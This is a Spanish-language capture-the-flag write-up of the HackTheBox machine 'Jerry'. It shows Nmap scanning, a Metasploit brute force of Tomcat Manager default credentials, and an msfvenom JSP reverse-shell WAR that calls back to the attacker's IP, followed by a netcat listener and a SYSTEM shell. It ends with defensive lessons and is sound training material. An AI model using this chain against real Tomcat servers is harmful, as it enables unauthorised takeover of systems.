# Jerry — HackTheBox

<img src="../../../img/writeups/hackthebox-facil-jerry.svg" width="100%" alt="Jerry">

**Dificultad:** Fácil | **SO:** Windows | **Fecha:** 28/12/2026 | **Autor:** krinoxx | **Plataforma:** [Jerry (HackTheBox)](https://app.hackthebox.com/machines/Jerry)

Máquina fácil de HackTheBox centrada en un único servicio: un Apache Tomcat 7.0.88 expuesto en el puerto 8080. El Tomcat Manager usa credenciales por defecto/débiles, lo que permite acceder al panel de administración y desplegar una aplicación WAR maliciosa que, al ejecutarse, entrega una shell reversa con privilegios de `NT AUTHORITY\SYSTEM` directamente, sin ninguna fase adicional de escalada.

## Índice
- [Reconocimiento](#reconocimiento)
- [Enumeración web](#enumeración-web)
- [Acceso inicial](#acceso-inicial)
- [Escalada de privilegios](#escalada-de-privilegios)
- [Lecciones aprendidas](#lecciones-aprendidas)
  - [Desde el punto de vista del atacante](#desde-el-punto-de-vista-del-atacante)
  - [Desde el punto de vista del defensor](#desde-el-punto-de-vista-del-defensor)

---

## Reconocimiento

Se lanza un escaneo rápido de todos los puertos TCP con Nmap, con descubrimiento de host desactivado (`-Pn`), sin resolución de DNS y a ritmo alto (`--min-rate 5000`), guardando la salida en formato "grepable" (`-oG allPorts`).

#### Captura 01 — nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn contra todos los puertos TCP

<img src="capturas/01-nmap-allports.png" width="100%">

```
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.8.41 -oG allPorts
```

El único puerto abierto es el 8080/tcp (`http-proxy`), con TTL 127 (indicio de sistema Windows). Al ser un único puerto, se lanza directamente un escaneo de versiones y scripts por defecto (`-sCV`) sobre él.

#### Captura 02 — nmap -sCV dirigido al puerto 8080

<img src="capturas/02-nmap-scv.png" width="100%">

```
nmap -sCV -p8080 10.129.8.41 -oN targeted
```

El resultado confirma un **Apache Tomcat/Coyote JSP engine 1.1**, versión **7.0.88** (según el título de la página, `Apache Tomcat/7.0.88`). Tomcat es un servidor de aplicaciones Java que incluye, por defecto, un panel de administración (`/manager/html`) protegido por autenticación básica, candidato habitual a credenciales débiles o por defecto.

## Enumeración web

Al visitar `/manager/html` aparece un cuadro de autenticación básica del navegador, confirmando que el Tomcat Manager está accesible pero requiere credenciales.

#### Captura 03 — Cuadro de autenticación básica al acceder a /manager/html

<img src="capturas/03-manager-auth-prompt.png" width="100%">

En vez de probar credenciales a mano, se usa el módulo de Metasploit `auxiliary/scanner/http/tomcat_mgr_login`, que prueba combinaciones conocidas de usuario/contraseña por defecto de Tomcat contra el endpoint del manager.

#### Captura 04 — msfconsole con auxiliary/scanner/http/tomcat_mgr_login configurado contra el puerto 8080

<img src="capturas/04-msf-tomcat-mgr-login.png" width="100%">

```
use auxiliary/scanner/http/tomcat_mgr_login
set RHOSTS 10.129.8.41
set RPORT 8080
run
```

Tras varios intentos fallidos con combinaciones típicas (`admin:admin`, `admin:manager`, `tomcat:tomcat`...), el módulo encuentra una combinación válida: **`tomcat:s3cret`**.

#### Captura 05 — LOGIN Successful: tomcat:s3cret entre los intentos del escáner

<img src="capturas/05-msf-login-exitoso.png" width="100%">

Con esas credenciales se accede al Tomcat Web Application Manager, donde se listan las aplicaciones desplegadas y, lo más importante, se dispone de los controles para desplegar una nueva aplicación WAR desde el propio panel.

#### Captura 06 — Tomcat Web Application Manager autenticado con tomcat:s3cret, con el formulario de despliegue de WAR

<img src="capturas/06-tomcat-manager-panel.png" width="100%">

## Acceso inicial

Dado que el Tomcat Manager permite desplegar aplicaciones WAR arbitrarias y estas se ejecutan con los privilegios del proceso de Tomcat, se genera un payload en formato WAR con `msfvenom` que, al desplegarse, abre una shell reversa de Java/JSP hacia la máquina atacante.

#### Captura 07 — msfvenom generando shell.war con payload java/jsp_shell_reverse_tcp

<img src="capturas/07-msfvenom-war.png" width="100%">

```
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.115.114 LPORT=443 -f war -o shell.war
```

El fichero `shell.war` se sube y despliega desde el propio formulario "WAR file to deploy" del panel del Manager.

#### Captura 08 — Formulario "WAR file to deploy" con shell.war seleccionado para subir

<img src="capturas/08-deploy-shell-war.png" width="100%">

El despliegue se completa correctamente: la aplicación `/shell` aparece en la lista de aplicaciones como `Running: true`, lista para ser invocada.

#### Captura 09 — Listado de aplicaciones del Manager con /shell ya desplegada y en ejecución

<img src="capturas/09-shell-desplegada.png" width="100%">

Antes de acceder a la ruta desplegada, se deja un listener de Netcat a la escucha en el puerto indicado en el payload. Al visitar `http://10.129.8.41:8080/shell/` en el navegador, Tomcat ejecuta el JSP malicioso y se recibe la conexión reversa.

#### Captura 10 — Navegador accediendo a http://10.129.8.41:8080/shell/ para disparar el payload

<img src="capturas/10-visitando-shell.png" width="100%">

```
nc -nlvp 443
```

#### Captura 11 — Listener de Netcat recibiendo la conexión y whoami devolviendo nt authority\system

<img src="capturas/11-shell-system.png" width="100%">

La shell recibida corresponde ya a `nt authority\system`, el usuario con el que corre el servicio de Tomcat en esta máquina.

## Escalada de privilegios

No es necesaria ninguna fase de escalada: el servicio Apache Tomcat corre con privilegios de `NT AUTHORITY\SYSTEM`, así que la ejecución de código conseguida al desplegar el WAR malicioso entrega directamente el máximo privilegio del sistema. Con esa shell se leen ambas flags en el escritorio del Administrador.

#### Captura 12 — type de las flags user.txt y root.txt desde el escritorio del Administrador en la máquina víctima

<img src="capturas/12-flags.png" width="100%">

```
type 2FORTH~1.TXT
```

## Lecciones aprendidas

### Desde el punto de vista del atacante

- Cuando un único servicio expuesto es un servidor de aplicaciones conocido (Tomcat, JBoss, WebLogic...), merece la pena comprobar primero sus paneles de administración por defecto y credenciales débiles antes de buscar vulnerabilidades más complejas.
- Metasploit incluye módulos de fuerza bruta específicos para paneles conocidos (`tomcat_mgr_login`), más rápidos y fiables que probar credenciales a mano una por una.
- El Tomcat Manager, una vez autenticado, es en sí mismo un vector de ejecución de código: permite subir y desplegar un WAR arbitrario, que se ejecuta con los privilegios del propio proceso de Tomcat.
- `msfvenom` genera directamente payloads en formato WAR (`-f war`) listos para desplegarse en el Manager, sin pasos intermedios de empaquetado manual.

### Desde el punto de vista del defensor

- Cambiar las credenciales por defecto del Tomcat Manager (o eliminarlo por completo si no es necesario en producción) elimina este vector de ataque de raíz.
- Restringir el acceso a `/manager/html` por IP o detrás de una VPN/red interna, ya que no debería estar expuesto a cualquier origen.
- Ejecutar el servicio de Tomcat con una cuenta de servicio de bajo privilegio en lugar de `SYSTEM`, para que una ejecución de código a través del Manager no comprometa todo el sistema.
- Mantener Tomcat actualizado y auditar periódicamente qué aplicaciones hay desplegadas, detectando despliegues no autorizados como el WAR malicioso de este caso.

---

*Writeup educativo en entorno controlado.*
